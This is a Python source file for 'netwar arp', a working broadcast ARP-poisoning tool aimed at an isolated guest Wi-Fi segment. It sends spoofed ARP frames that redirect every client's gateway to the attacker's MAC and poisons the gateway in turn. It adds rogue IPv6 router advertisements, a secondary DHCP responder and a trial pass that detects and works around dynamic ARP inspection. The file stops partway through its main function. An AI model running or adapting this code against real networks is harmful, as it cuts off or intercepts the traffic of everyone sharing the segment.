#!/usr/bin/env python3
"""netwar arp - broadcast ARP poisoner for one isolated guest segment.

The target segment isolates clients, so a claim addressed unicast to a victim
is dropped before it arrives.  Every cut and restore frame therefore leaves
with the Ethernet broadcast address.  The IPv6 router advertisement goes out
twice per host: once to the all-nodes multicast mapping and once unicast to
the host's own MAC.

Modes
  --dry-run           build the whole frame set, hexdump it, write a pcap, and
                      transmit nothing (no root, no interface needed)
  --fake-link PATH    run the normal timing, timeout and rollback but write
                      every frame to a pcap instead of the interface
  (default)           raw AF_PACKET transmit on the configured interface; the
                      raw socket, the neighbour entry and power save need root

--engage adds what the method depends on locally: a permanent neighbour entry
for the gateway, power save off, and a 10 s trial pass that detects dynamic ARP
inspection before the run.  Without the trial the poisoning is blind to DAI.
"""

import argparse
import ipaddress
import json
import os
import random
import re
import signal
import socket
import struct
import subprocess
import sys
import threading
import time
from collections import namedtuple

import linkops

try:
    import tomllib
except ImportError:  # Python < 3.11
    tomllib = None

VERSION = "1.0.0"

ETH_P_ARP = 0x0806
ARP_REQ = 1
ARP_REP = 2
BCAST_MAC = "ff:ff:ff:ff:ff:ff"
ZERO_MAC = "00:00:00:00:00:00"

FRAMES_PER_HOST = 3      # broadcast op=2, broadcast op=1, broadcast op=2 to the gateway
MIN_HOSTS = 20           # below this the run is refused, not silently small
FPS_CAP = 120            # cluster-wide frames per second
PCAP_EPOCH = 1700000000  # fixed timestamp base so a dry-run pcap is stable

Host = namedtuple("Host", "ip mac")

DEFAULTS = {
    "iface": "wlan0",
    "gateway_ip": "",
    "gateway_mac": "",
    "subnet": "",
    "exclude": [],
    "pass_interval_ms": 300,
    "timeout_s": 60,
    "my_ip": "",
    "my_mac": "",
    "control_iface": "",
    "peers": [],
    "ra": True,
    "dhcp": True,
}
SITE_FIELDS = ("iface", "gateway_ip", "gateway_mac", "subnet", "exclude",
               "pass_interval_ms", "timeout_s", "my_ip", "my_mac",
               "control_iface", "peers", "ra", "dhcp")


class ArpError(Exception):
    pass


def log(msg):
    print("[arp] %s" % msg, flush=True)


# ---------------------------------------------------------------------------
# addresses and frames
# ---------------------------------------------------------------------------

def valid_mac(mac):
    return bool(re.match(r"^([0-9a-fA-F]{2}:){5}[0-9a-fA-F]{2}$", str(mac)))


def valid_ipv4(ip):
    try:
        socket.inet_aton(str(ip))
    except OSError:
        return False
    return str(ip).count(".") == 3


def ipkey(ip):
    return tuple(int(p) for p in ip.split("."))


def ip_bytes(ip):
    return socket.inet_aton(ip)


def mac_bytes(mac):
    return bytes(int(p, 16) for p in mac.split(":"))


def bytes_to_mac(b):
    return ":".join("%02x" % x for x in b)


def arp_frame(eth_dst, eth_src, op, sha, spa, tha, tpa):
    payload = struct.pack(
        "!HHBBH6s4s6s4s",
        0x0001,                       # hardware type: Ethernet
        0x0800,                       # protocol: IPv4
        6, 4, op,
        mac_bytes(sha), socket.inet_aton(spa),
        mac_bytes(tha), socket.inet_aton(tpa),
    )
    return mac_bytes(eth_dst) + mac_bytes(eth_src) + \
        struct.pack("!H", ETH_P_ARP) + payload


def poison_broadcast(host, site):
    """Victim direction: "the gateway is at my MAC", broadcast on the segment."""
    return arp_frame(BCAST_MAC, site["my_mac"], ARP_REP, site["my_mac"],
                     site["gateway_ip"], host.mac, host.ip)


def poison_request(host, site):
    """The op=1 twin: many stacks only refresh from a request's sender fields."""
    return arp_frame(BCAST_MAC, site["my_mac"], ARP_REQ, site["my_mac"],
                     site["gateway_ip"], ZERO_MAC, host.ip)


def poison_gateway(host, site):
    """Gateway direction: "this host is at my MAC", broadcast like the rest.

    An isolated guest segment filters unicast between clients, so a claim
    addressed to the gateway's MAC is dropped before the gateway sees it.
    Every cut frame therefore leaves with the broadcast address, and the
    gateway learns the claim from the same flooded frame the hosts do.
    """
    return arp_frame(BCAST_MAC, site["my_mac"], ARP_REP,
                     site["my_mac"], host.ip,
                     site["gateway_mac"], site["gateway_ip"])


def restore_frame(host, site):
    """Real MACs back in the payload, broadcast, our own Ethernet source."""
    return arp_frame(BCAST_MAC, site["my_mac"], ARP_REP,
                     site["gateway_mac"], site["gateway_ip"],
                     host.mac, host.ip)


def describe(frame):
    if len(frame) < 42:
        return "short frame len=%d" % len(frame)
    eth_dst = bytes_to_mac(frame[0:6])
    eth_src = bytes_to_mac(frame[6:12])
    ethertype = struct.unpack("!H", frame[12:14])[0]
    op = struct.unpack("!H", frame[20:22])[0]
    sha = bytes_to_mac(frame[22:28])
    spa = socket.inet_ntoa(frame[28:32])
    tha = bytes_to_mac(frame[32:38])
    tpa = socket.inet_ntoa(frame[38:42])
    return ("eth_dst=%s eth_src=%s type=0x%04x op=%d sha=%s spa=%s "
            "tha=%s tpa=%s len=%d"
            % (eth_dst, eth_src, ethertype, op, sha, spa, tha, tpa, len(frame)))


def hexdump(data):
    rows = []
    for off in range(0, len(data), 16):
        chunk = data[off:off + 16]
        hx = " ".join("%02x" % b for b in chunk)
        text = "".join(chr(b) if 32 <= b < 127 else "." for b in chunk)
        rows.append("%04x  %-47s  %s" % (off, hx, text))
    return "\n".join(rows)


def write_pcap(path, frames):
    """Classic little-endian pcap, linktype 1, fixed timestamps (deterministic)."""
    with open(path, "wb") as fh:
        fh.write(struct.pack("<IHHiIII", 0xA1B2C3D4, 2, 4, 0, 0, 65535, 1))
        for i, frame in enumerate(frames):
            sec = PCAP_EPOCH + i // 1000
            usec = (i * 1000) % 1000000
            fh.write(struct.pack("<IIII", sec, usec, len(frame), len(frame)))
            fh.write(frame)


# ---------------------------------------------------------------------------
# config
# ---------------------------------------------------------------------------

def default_config_path():
    return os.path.join(os.path.dirname(os.path.abspath(__file__)),
                        "netwar.toml")


def load_site(args):
    path = args.config or default_config_path()
    data = {}
    if os.path.exists(path):
        if tomllib is None:
            raise ArpError("tomllib is missing (Python 3.11+ needed for %s)" % path)
        try:
            with open(path, "rb") as fh:
                doc = tomllib.load(fh)
        except Exception as e:
            raise ArpError("cannot read %s: %s" % (path, e))
        data = doc.get("site", doc)
        if not isinstance(data, dict):
            raise ArpError("%s: [site] must be a table" % path)
    elif args.config:
        raise ArpError("config not found: %s" % path)

    site = dict(DEFAULTS)
    for key in SITE_FIELDS:
        if key in data:
            site[key] = data[key]

    overrides = {
        "iface": args.iface,
        "gateway_ip": args.gateway_ip,
        "gateway_mac": args.gateway_mac,
        "subnet": args.subnet,
        "exclude": args.exclude,
        "pass_interval_ms": args.pass_interval_ms,
        "timeout_s": args.timeout_s,
        "my_ip": args.my_ip,
        "my_mac": args.my_mac,
        "control_iface": args.control_iface,
        "peers": args.peer,
        "ra": args.ra,
        "dhcp": args.dhcp,
    }
    for key, value in overrides.items():
        if value is not None:
            site[key] = value
    site["config_path"] = path

    if not site["gateway_ip"] or not valid_ipv4(site["gateway_ip"]):
        raise ArpError("gateway_ip is missing or not IPv4 (netwar.toml)")
    if not site["gateway_mac"] or not valid_mac(site["gateway_mac"]):
        raise ArpError("gateway_mac is missing or not a MAC address (netwar.toml)")
    if not site["subnet"]:
        raise ArpError("subnet is missing (netwar.toml)")
    try:
        site["network"] = ipaddress.ip_network(str(site["subnet"]), strict=False)
    except ValueError as e:
        raise ArpError("subnet %r: %s" % (site["subnet"], e))
    if not site["iface"]:
        raise ArpError("iface is missing (netwar.toml)")
    try:
        site["pass_interval_ms"] = float(site["pass_interval_ms"])
        site["timeout_s"] = float(site["timeout_s"])
    except (TypeError, ValueError):
        raise ArpError("pass_interval_ms and timeout_s must be numbers")
    if site["pass_interval_ms"] <= 0:
        raise ArpError("pass_interval_ms must be greater than 0")
    if site["timeout_s"] <= 0:
        raise ArpError("timeout_s must be greater than 0")
    for key in ("ra", "dhcp"):
        if isinstance(site[key], str):
            site[key] = site[key].lower() not in ("0", "false", "no", "off")

    raw_exclude = site["exclude"]
    if isinstance(raw_exclude, str):
        raw_exclude = re.split(r"[,\s]+", raw_exclude.strip())
        raw_exclude = [x for x in raw_exclude if x]
    if not isinstance(raw_exclude, list):
        raise ArpError("exclude must be a list of addresses or CIDRs")
    nets = []
    for item in raw_exclude:
        try:
            nets.append(ipaddress.ip_network(str(item), strict=False))
        except ValueError:
            raise ArpError("exclude %r is not an address or CIDR" % (item,))
    site["control_iface"] = (site.get("control_iface") or "").strip()
    if site["control_iface"] and site["control_iface"] == site["iface"]:
        raise ArpError(
            "control_iface and iface are both %s - the control link must "
            "not carry the attack" % site["iface"])
    peers = site.get("peers") or []
    if isinstance(peers, str):
        peers = [p for p in re.split(r"[,\s]+", peers.strip()) if p]
    for peer in peers:
        if not valid_ipv4(peer):
            raise ArpError("peer %r is not IPv4" % (peer,))
        nets.append(ipaddress.ip_network("%s/32" % peer))
    site["peers"] = list(peers)
    site["control_ip"] = ""
    if site["control_iface"]:
        cip, cplen = linkops.iface_ipv4_plen(site["control_iface"])
        if cip:
            site["control_ip"] = cip
            # the control link itself must never be a target, nor may any
            # host on its subnet be swept as one
            nets.append(ipaddress.ip_network("%s/%d" % (cip, cplen),
                                             strict=False))
    site["exclude_nets"] = nets

    for key in ("my_ip", "my_mac"):
        site[key] = (site[key] or "").strip()
    if site["my_mac"] and not valid_mac(site["my_mac"]):
        raise ArpError("my_mac %r is not a MAC address" % site["my_mac"])
    if site["my_ip"] and not valid_ipv4(site["my_ip"]):
        raise ArpError("my_ip %r is not IPv4" % site["my_ip"])
    return site


def iface_ipv4(iface):
    try:
        out = subprocess.run(["ip", "-4", "-o", "addr", "show", "dev", iface],
                             capture_output=True, text=True, timeout=4).stdout
    except Exception:
        return None
    m = re.search(r"inet (\d+\.\d+\.\d+\.\d+)", out)
    return m.group(1) if m else None


def iface_mac(iface):
    try:
        with open("/sys/class/net/%s/address" % iface) as fh:
            mac = fh.read().strip()
    except Exception:
        return None
    return mac if valid_mac(mac) else None


# ---------------------------------------------------------------------------
# host table
# ---------------------------------------------------------------------------

def read_host_file(path):
    """A recon capture: JSON {"gateway": {...}, "hosts": [...]} or arp-scan text."""
    try:
        with open(path) as fh:
            text = fh.read()
    except OSError as e:
        raise ArpError("cannot read hosts file %s: %s" % (path, e))
    rows = []
    if text.lstrip().startswith("{"):
        try:
            doc = json.loads(text)
        except ValueError as e:
            raise ArpError("%s: bad JSON: %s" % (path, e))
        raw = doc.get("hosts", []) if isinstance(doc, dict) else doc
        for row in raw:
            if isinstance(row, dict):
                rows.append((str(row.get("ip", "")), str(row.get("mac", ""))))
            elif isinstance(row, (list, tuple)) and len(row) >= 2:
                rows.append((str(row[0]), str(row[1])))
        gw = doc.get("gateway") if isinstance(doc, dict) else None
        if isinstance(gw, dict):
            log("recon gateway row: %s / %s" % (gw.get("ip", "?"), gw.get("mac", "?")))
    else:
        for line in text.splitlines():
            line = line.strip()
            if not line or line.startswith("#"):
                continue
            m = re.match(r"^(\d+\.\d+\.\d+\.\d+)\s+([0-9a-fA-F:]{17})", line)
            if m:
                rows.append((m.group(1), m.group(2)))
    return rows


def select_hosts(rows, site):
    dropped = 0
    kept = []
    seen = set()
    gw = site["gateway_ip"]
    me = site["my_ip"]
    for ip, mac in rows:
        ip = ip.strip()
        mac = mac.strip().lower().replace("-", ":")
        if not valid_ipv4(ip) or not valid_mac(mac):
            dropped += 1
            continue
        if ip == gw or (me and ip == me) or ip in seen:
            dropped += 1
            continue
        addr = ipaddress.ip_address(ip)
        if any(addr in net for net in site["exclude_nets"]):
            dropped += 1
            continue
        seen.add(ip)
        kept.append(Host(ip, mac))
    kept.sort(key=lambda h: ipkey(h.ip))
    return kept, dropped


def arp_scan(site, timeout=1.5):
    """Sweep the configured subnet with broadcast ARP requests."""
    my_ip = site["my_ip"]
    my_mac = site["my_mac"]
    sock = linkops.open_raw(site["iface"], ETH_P_ARP)
    sock.settimeout(0.2)
    targets = list(site["network"].hosts())[:1024]
    frames = [arp_frame(BCAST_MAC, my_mac, ARP_REQ, my_mac, my_ip,
                        ZERO_MAC, str(ip)) for ip in targets]
    try:
        for frame in frames:
            try:
                sock.send(frame)
            except OSError:
                pass
        found = {}
        end = time.monotonic() + timeout
        while time.monotonic() < end:
            try:
                data = sock.recv(2048)
            except socket.timeout:
                continue
            except OSError:
                break
            if len(data) < 42 or struct.unpack("!H", data[12:14])[0] != ETH_P_ARP:
                continue
            if struct.unpack("!H", data[20:22])[0] != ARP_REP:
                continue
            ip = socket.inet_ntoa(data[28:32])
            mac = bytes_to_mac(data[22:28])
            found[ip] = mac
    finally:
        sock.close()
    return list(found.items())


def load_hosts(args, site):
    if args.hosts:
        rows = read_host_file(args.hosts)
        source = os.path.basename(args.hosts)
    else:
        rows = arp_scan(site)
        source = "arp-scan %s" % site["subnet"]
    kept, dropped = select_hosts(rows, site)
    log("host table: %d hosts from %s (%d dropped: gateway/self/exclude)"
        % (len(kept), source, dropped))
    if len(kept) < MIN_HOSTS:
        raise ArpError("only %d hosts after exclusions, need at least %d - "
                       "refusing to run" % (len(kept), MIN_HOSTS))
    return kept


# ---------------------------------------------------------------------------
# scheduling
# ---------------------------------------------------------------------------

def build_plan(hosts, workers=1, pass_interval_ms=300.0, op1_only=False):
    """Sort the table and assign entry i to worker i mod N.

    A pass is one worker walking its whole shard with no sleep between
    targets; the caller then sleeps pass_interval_ms plus jitter.  The
    cluster-wide rate is capped at FPS_CAP by raising the pass interval
    instead of dropping frames.
    """
    hosts = sorted(hosts, key=lambda h: ipkey(h.ip))
    per_host = 1 if op1_only else FRAMES_PER_HOST
    total = len(hosts) * per_host
    floor_ms = (total * 1000.0 / FPS_CAP) if total else 0.0
    pass_interval_ms = max(float(pass_interval_ms), floor_ms)
    n = max(1, min(int(workers), len(hosts) or 1))
    plan = []
    for i in range(n):
        plan.append({"index": i, "hosts": hosts[i::n]})
    return {
        "workers": n,
        "pass_interval_ms": pass_interval_ms,
        "floor_ms": floor_ms,
        "total_frames": total,
        "rate_fps": (total / (pass_interval_ms / 1000.0))
        if pass_interval_ms else 0.0,
        "groups": plan,
        "op1_only": op1_only,
    }


def overrun_line(duration_ms, pass_interval_ms):
    """Warning text when a measured pass ran past its configured interval."""
    if duration_ms <= float(pass_interval_ms):
        return None
    return ("pass overrun: %.0f ms > %.0f ms configured - keeping "
            "pass_interval_ms=%.0f" % (duration_ms, pass_interval_ms,
                                       pass_interval_ms))


# ---------------------------------------------------------------------------
# sinks
# ---------------------------------------------------------------------------

class SocketSink(object):
    def __init__(self, iface):
        self.sock = linkops.open_raw(iface, 0)
        self.count = 0
        self.lock = threading.Lock()

    def send(self, frame):
        self.sock.send(frame)
        with self.lock:
            self.count += 1

    def close(self):
        try:
            self.sock.close()
        except OSError:
            pass


class PcapSink(object):
    def __init__(self, path):
        self.fh = open(path, "wb")
        self.fh.write(struct.pack("<IHHiIII", 0xA1B2C3D4, 2, 4, 0, 0, 65535, 1))
        self.count = 0
        self.lock = threading.Lock()

    def send(self, frame):
        with self.lock:
            index = self.count
            self.count += 1
            sec = PCAP_EPOCH + index // 1000
            usec = (index * 1000) % 1000000
            self.fh.write(struct.pack("<IIII", sec, usec, len(frame), len(frame)))
            self.fh.write(frame)
            self.fh.flush()

    def close(self):
        try:
            self.fh.close()
        except OSError:
            pass


# ---------------------------------------------------------------------------
# --engage: neighbour entry, power save, trial pass
# ---------------------------------------------------------------------------

def run_quiet(cmd, timeout=5):
    try:
        p = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout)
        return p.returncode, (p.stdout or "") + (p.stderr or "")
    except FileNotFoundError:
        return 127, ""
    except Exception as e:
        return 1, str(e)


class Engager(object):
    def __init__(self, site, simulate=False):
        self.site = site
        self.simulate = simulate
        self.power_save = None
        self.prepared = False

    def _run(self, cmd, tag="engage"):
        log("%s: %s" % (tag, " ".join(cmd)))
        if self.simulate:
            return 0
        rc, out = run_quiet(cmd)
        if rc != 0:
            log("%s returned %d: %s" % (tag, rc, out.strip()[:160]))
        return rc

    def prepare(self):
        iface = self.site["iface"]
        gw, gw_mac = self.site["gateway_ip"], self.site["gateway_mac"]
        rc, out = run_quiet(["iw", "dev", iface, "get", "power_save"])
        if "on" in out.lower().split():
            self.power_save = "on"
        elif "off" in out.lower().split():
            self.power_save = "off"
        if not self.simulate:
            self._run(["ip", "neigh", "replace", gw, "lladdr", gw_mac,
                       "dev", iface, "nud", "permanent"])
            self._run(["iw", "dev", iface, "set", "power_save", "off"])
        else:
            log("engage: ip neigh replace %s lladdr %s dev %s nud permanent"
                % (gw, gw_mac, iface))
            log("engage: iw dev %s set power_save off" % iface)
        self.prepared = True

    def restore(self):
        if not self.prepared:
            return
        iface = self.site["iface"]
        want = self.power_save or "on"
        self._run(["iw", "dev", iface, "set", "power_save", want], tag="rollback")
        self._run(["ip", "neigh", "replace", self.site["gateway_ip"],
                   "lladdr", self.site["gateway_mac"], "dev", iface,
                   "nud", "reachable"], tag="rollback")


def trial(site, host, sink, forced=None, simulate=False, seconds=10.0):
    """Two phases around one host.

    Phase A, before anything is poisoned: arping the gateway and the host
    must both return their real MAC.  Either returning nothing means ARP is
    not passing on this segment, so the verdict is "blocked" and nothing is
    cut.  Phase B refreshes the host for `seconds`; only a host that keeps
    answering with its real MAC is "dai", which falls to op=1 only at 400 ms.
    """
    if forced == "blocked":
        log("trial: forced result=blocked - ARP is not passing on this "
            "segment")
        return "blocked"
    if forced == "dai":
        log("trial: forced result=dai - DAI suspected, op=1 only at 400 ms")
        return "dai"
    if forced == "pass":
        log("trial: forced result=pass - normal frame set")
        return "pass"
    if simulate:
        log("trial: simulated on the fake link -> pass (host %s)" % host.ip)
        return "pass"

    # Phase A, before a single claim goes out: the gateway and the host both
    # have to answer arping with their real MAC. If either returns nothing,
    # ARP is not passing on this segment (isolation, a switched middlebox, the
    # wrong interface) and poisoning can only look like a network fault.
    missing_arping = False
    for label, ip, mac in (("gateway", site["gateway_ip"],
                            site["gateway_mac"]),
                           ("host", host.ip, host.mac)):
        rc, out = run_quiet(["arping", "-c", "1", "-w", "1", "-I",
                             site["iface"], ip], 3)
        if rc == 127:
            missing_arping = True
            log("trial: arping is missing - phase A cannot check the %s"
                % label)
            continue
        if mac not in out.lower():
            log("trial: phase A: arping %s returned no reply with %s"
                % (ip, mac))
            log("trial: ARP blocked - the %s did not answer, stopping "
                "before the cut" % label)
            return "blocked"
        log("trial: phase A: %s answers arping with its real MAC" % ip)
    if missing_arping:
        log("trial: phase A incomplete - phase B only")

    lost = 0
    samples = 0
    real = 0
    arping_seen = 0
    end = time.monotonic() + seconds
    while time.monotonic() < end:
        for _ in range(5):
            sink.send(poison_broadcast(host, site))
            sink.send(poison_request(host, site))
            time.sleep(0.04)
        samples += 1
        rc, _ = run_quiet(["ping", "-c", "1", "-W", "1", site["gateway_ip"]], 3)
        if rc != 0:
            lost += 1
        rc, out = run_quiet(["arping", "-c", "1", "-w", "1", "-I",
                             site["iface"], host.ip], 3)
        if rc == 127:
            continue
        arping_seen += 1
        if host.mac in out.lower():
            real += 1
    loss_pct = (100.0 * lost / samples) if samples else 0.0
    log("trial: %s gateway loss=%d%% (%d/%d) host_real_mac=%d/%d arping=%d"
        % (host.ip, int(loss_pct), lost, samples, real, samples, arping_seen))
    if arping_seen == 0:
        log("trial: arping is missing, only the gateway path was measured")
        if int(loss_pct) == 0:
            log("trial: pass - the gateway path survived the claim")
            return "pass"
        log("trial: DAI suspected - the gateway path broke during the claim")
        return "dai"
    # Accept only when both halves agree: the gateway path is intact and the
    # host stopped answering with its real MAC. A host that keeps its real MAC
    # is talking to the gateway past our claim, which is what DAI looks like
    # from here, and the op=1-only retry is the branch that can still work.
    if real > 0:
        log("trial: DAI suspected - the host kept answering with its real MAC "
            "(%d/%d)" % (real, arping_seen))
        return "dai"
    if int(loss_pct) == 0:
        log("trial: pass - gateway path intact and the host dropped its real MAC")
        return "pass"
    log("trial: DAI suspected - the gateway path broke during the claim")
    return "dai"


# ---------------------------------------------------------------------------
# the run loop
# ---------------------------------------------------------------------------

def run_pass(site, hosts, sink, stop, workers, op1_only):
    """One pass: the whole owned shard, back to back, then the gateway claims."""
    plan = build_plan(hosts, workers, site["pass_interval_ms"], op1_only)
    site["pass_interval_ms"] = plan["pass_interval_ms"]

    def worker(entry):
        try:
            for host in entry["hosts"]:
                if stop.is_set():
                    return
                if not op1_only:
                    sink.send(poison_broadcast(host, site))
                sink.send(poison_request(host, site))
        except Exception as e:  # one dead worker must not kill the pass
            log("worker %d failed: %s" % (entry["index"], e))
            stop.set()

    started = time.monotonic()
    threads = [threading.Thread(target=worker, args=(entry,), daemon=True)
               for entry in plan["groups"]]
    for thread in threads:
        thread.start()
    for thread in threads:
        thread.join()

    if not op1_only and not stop.is_set():
        for host in sorted(hosts, key=lambda h: ipkey(h.ip)):
            try:
                sink.send(poison_gateway(host, site))
            except Exception as e:
                log("gateway pass failed: %s" % e)
                stop.set()
                break
    duration_ms = (time.monotonic() - started) * 1000.0
    return plan, duration_ms


def rollback(site, hosts, sink, engager, ra=None, dhcp=None, rounds=2, gap=0.1):
    """Re-announce the real gateway, withdraw the dead RA, undo local state."""
    log("rollback: restoring %d hosts (broadcast op=2, %d rounds %d ms apart)"
        % (len(hosts), rounds, int(gap * 1000)))
    for index in range(rounds):
        for host in hosts:
            sink.send(restore_frame(host, site))
        if index + 1 < rounds:
            time.sleep(gap)
    log("rollback: restore frames written=%d" % (len(hosts) * rounds))
    if ra is not None:
        ra.withdraw()
        log("rollback: IPv6 dead-router RA withdrawn")
        ra.stop()
    if dhcp is not None:
        dhcp.stop()
        log("rollback: DHCP responder stopped (%d packet(s))" % dhcp.sent)
    engager.restore()


def lease_lost(site):
    if not site["my_ip"]:
        return False
    current = iface_ipv4(site["iface"])
    return current != site["my_ip"]


def run(site, hosts, args):
    fake = bool(args.fake_link)
    sink = PcapSink(args.fake_link) if fake else SocketSink(site["iface"])
    engager = Engager(site, simulate=fake)
    stop = threading.Event()
    op1_only = False
    rolled_back = False

    def on_sigint(signum, frame):
        log("SIGINT: stopping and rolling back")
        stop.set()

    previous = None
    try:
        previous = signal.signal(signal.SIGINT, on_sigint)
    except ValueError:
        pass  # not the main thread (tests import the module)

    ra = None
    dhcp = None
    monitor = None
    table = None
    try:
        if not fake:
            protected = {site["gateway_ip"]}
            if site["my_ip"]:
                protected.add(site["my_ip"])
            protected.update(site.get("peers") or [])
            table = linkops.HostTable(site["network"], protected)
            table.merge([(h.ip, h.mac) for h in hosts])
            monitor = linkops.HostMonitor(site["iface"], table, MIN_HOSTS)
            monitor.start()
            if site.get("ra", True):
                ra = linkops.RAInjector(
                    site["iface"], site["my_mac"],
                    macs=lambda: list(table.snapshot().values()))
                ra.start()
            if site.get("dhcp", True):
                dhcp = linkops.DHCPResponder(site["iface"], site["my_mac"])
                dhcp.start()
        trial_host = hosts[0]
        if args.trial_host:
            match = [h for h in hosts if h.ip == args.trial_host]
            if not match:
                raise ArpError("trial host %s is not in the host table"
                               % args.trial_host)
            trial_host = match[0]
        if args.engage:
            engager.prepare()
            verdict = trial(site, trial_host, sink,
                            forced=args.trial_result, simulate=fake)
            if verdict == "blocked":
                # Nothing is poisoned yet: abort instead of cutting a segment
                # that cannot answer ARP.
                raise ArpError("ARP blocked: phase A arping returned no "
                               "reply, nothing was cut")
            if verdict == "dai":
                op1_only = True
                site["pass_interval_ms"] = 400.0
        elif args.trial_result == "dai":
            op1_only = True
            site["pass_interval_ms"] = 400.0
            log("trial: forced result=dai - op=1 only at 400 ms")

        plan = build_plan(hosts, args.workers, site["pass_interval_ms"],
                          op1_only)
        if plan["floor_ms"] > float(site["pass_interval_ms"]):
            log("plan: pass interval raised to %.0f ms for the %d fps cap"
                % (plan["pass_interval_ms"], FPS_CAP))
        log("run: workers=%d pass_interval_ms=%.0f frames_per_pass=%d "
            "rate=%.1f fps"
            % (plan["workers"], plan["pass_interval_ms"],
               plan["total_frames"], plan["rate_fps"]))
        log("run: timeout_s=%.1f interface=%s%s"
            % (site["timeout_s"], site["iface"],
               "" if not fake else " (fake link, nothing transmitted)"))

        timed_out = {"fired": False}

        def on_timeout():
            # hard stop: the timer ends the cycle in progress, not the next one
            timed_out["fired"] = True
            log("run: timeout_s=%.1f reached" % site["timeout_s"])
            stop.set()

        timer = threading.Timer(site["timeout_s"], on_timeout)
        timer.daemon = True
        timer.start()
        passes = 0
        try:
            while not stop.is_set():
                cycle_hosts = hosts
                if table is not None:
                    if table.resweep.is_set():
                        table.resweep.clear()
                        added = table.merge(arp_scan(site))
                        log("table: re-swept (%d host(s), +%d)" %
                            (len(table), added))
                    current = table.snapshot()
                    if len(current) >= MIN_HOSTS:
                        cycle_hosts = [Host(ip, mac) for ip, mac in
                                       sorted(current.items(),
                                              key=lambda kv: ipkey(kv[0]))]
                plan, duration_ms = run_pass(site, cycle_hosts, sink, stop,
                                             args.workers, op1_only)
                passes += 1
                rate = (plan["total_frames"] / (duration_ms / 1000.0)
                        if duration_ms else 0.0)
                log("pass: %d frames in %.0f ms (%.1f fps)"
                    % (plan["total_frames"], duration_ms, rate))
                warning = overrun_line(duration_ms,
                                       site["pass_interval_ms"])
                if warning:
                    log(warning)
                if timed_out["fired"] or stop.is_set():
                    break
                if not fake and lease_lost(site):
                    log("run: lease on %s changed or vanished - rolling back"
                        % site["iface"])
                    break
                stop.wait((site["pass_interval_ms"] +
                           random.uniform(0.0, 100.0)) / 1000.0)
        finally:
            timer.cancel()
        log("run: %d passes, %d frames" % (passes, sink.count))
        rollback(site, hosts, sink, engager, ra, dhcp)
        rolled_back = True
        log("done: exit 0")
        return 0
    except KeyboardInterrupt:
        log("interrupted - rolling back")
        stop.set()
        if not rolled_back:
            rollback(site, hosts, sink, engager, ra, dhcp)
        return 0
    except Exception as e:
        log("error: %s" % e)
        try:
            if not rolled_back:
                rollback(site, hosts, sink, engager, ra, dhcp)
        except Exception as re_err:
            log("rollback failed: %s" % re_err)
        return 1
    finally:
        if monitor is not None:
            monitor.stop()
        if ra is not None:
            ra.stop()
        if dhcp is not None:
            dhcp.stop()
        sink.close()
        if previous is not None:
            try:
                signal.signal(signal.SIGINT, previous)
            except ValueError:
                pass


# ---------------------------------------------------------------------------
# --dry-run
# ---------------------------------------------------------------------------

def dry_run(site, hosts, args):
    op1_only = args.trial_result == "dai"
    plan = build_plan(hosts, args.workers, site["pass_interval_ms"],
                      op1_only)
    frames = []
    for host in sorted(hosts, key=lambda h: ipkey(h.ip)):
        frames.append(poison_broadcast(host, site))
        frames.append(poison_request(host, site))
    if not op1_only:
        for host in sorted(hosts, key=lambda h: ipkey(h.ip)):
            frames.append(poison_gateway(host, site))

    path = args.pcap or "netwar-dryrun.pcap"
    write_pcap(path, frames)

    print("# netwar arp dry run", flush=True)
    log("site iface=%s gateway=%s/%s subnet=%s my=%s/%s"
        % (site["iface"], site["gateway_ip"], site["gateway_mac"],
           site["subnet"], site["my_ip"] or "-", site["my_mac"] or "-"))
    log("host table: %d hosts" % len(hosts))
    log("plan: workers=%d pass_interval_ms=%.0f frames_per_pass=%d "
        "rate=%.1f fps%s"
        % (plan["workers"], plan["pass_interval_ms"], plan["total_frames"],
           plan["rate_fps"], " op1_only" if op1_only else ""))
    for index, frame in enumerate(frames, 1):
        print("# frame %04d %s" % (index, describe(frame)), flush=True)
        print(hexdump(frame), flush=True)
    log("dry run: %d frames -> %s (nothing transmitted)"
        % (len(frames), os.path.basename(path)))
    return 0


# ---------------------------------------------------------------------------
# CLI
# ---------------------------------------------------------------------------

def build_parser():
    p = argparse.ArgumentParser(
        prog="arp.py",
        description="Broadcast ARP poisoner for one isolated guest segment.")
    p.add_argument("--version", action="version", version="netwar arp " + VERSION)
    p.add_argument("--config", help="site file (default: netwar.toml beside this script)")
    p.add_argument("--iface", help="wireless interface")
    p.add_argument("--gateway-ip", help="gateway address")
    p.add_argument("--gateway-mac", help="gateway MAC")
    p.add_argument("--subnet", help="subnet to sweep, e.g. 192.168.50.0/24")
    p.add_argument("--exclude", help="addresses or CIDRs never touched (comma separated)")
    p.add_argument("--pass-interval-ms", "--interval-ms",
                   dest="pass_interval_ms", type=float,
                   help="one pass, milliseconds")
    p.add_argument("--timeout-s", type=float, help="hard stop, seconds")
    p.add_argument("--my-ip", help="local address (read from iface when empty)")
    p.add_argument("--my-mac", help="local MAC (read from iface when empty)")
    p.add_argument("--hosts", help="recon capture: JSON host table or arp-scan text")
    p.add_argument("--workers", type=int, default=1, help="sender workers (default 1)")
    p.add_argument("--dry-run", action="store_true",
                   help="build and hexdump the frame set, write a pcap, send nothing")
    p.add_argument("--pcap", help="pcap path for --dry-run")
    p.add_argument("--fake-link", metavar="PATH",
                   help="write frames to a pcap instead of the interface")
    p.add_argument("--engage", action="store_true",
                   help="neighbour entry, power save off, trial pass first")
    p.add_argument("--trial-result", choices=("pass", "dai", "blocked"),
                   help="force the trial branch (test hook)")
    p.add_argument("--trial-host",
                   help="host IP used for the trial pass (default: first host)")
    p.add_argument("--control-iface",
                   help="interface that must never carry a frame (asserted "
                        "different from --iface)")
    p.add_argument("--peer", action="append",
                   help="another Netwar device's address (never cut; repeatable)")
    p.add_argument("--no-ra", dest="ra", action="store_false", default=None,
                   help="do not advertise a dead IPv6 default route")
    p.add_argument("--no-dhcp", dest="dhcp", action="store_false",
                   default=None,
                   help="do not run the secondary DHCP responder")
    return p


def main(argv=None):
    args = build_parser().parse_args(argv)
    if args.dry_run and args.fake_link:
        print("[arp] error: --dry-run and --fake-link are separate modes")
        return 2
    try:
        site = load_site(args)
        if args.dry_run:
            if not args.hosts:
                raise ArpError("--dry-run needs --hosts (no interface is touched)")
        else:
            if not args.fake_link and os.geteuid() != 0:
                raise ArpError("raw ARP needs root (sudo python3 arp.py ...)")
            if not site["my_mac"]:
                mac = iface_mac(site["iface"])
                if not mac:
                    raise ArpError("cannot read the MAC of %s; set my_mac"
                                   % site["iface"])
                site["my_mac"] = mac
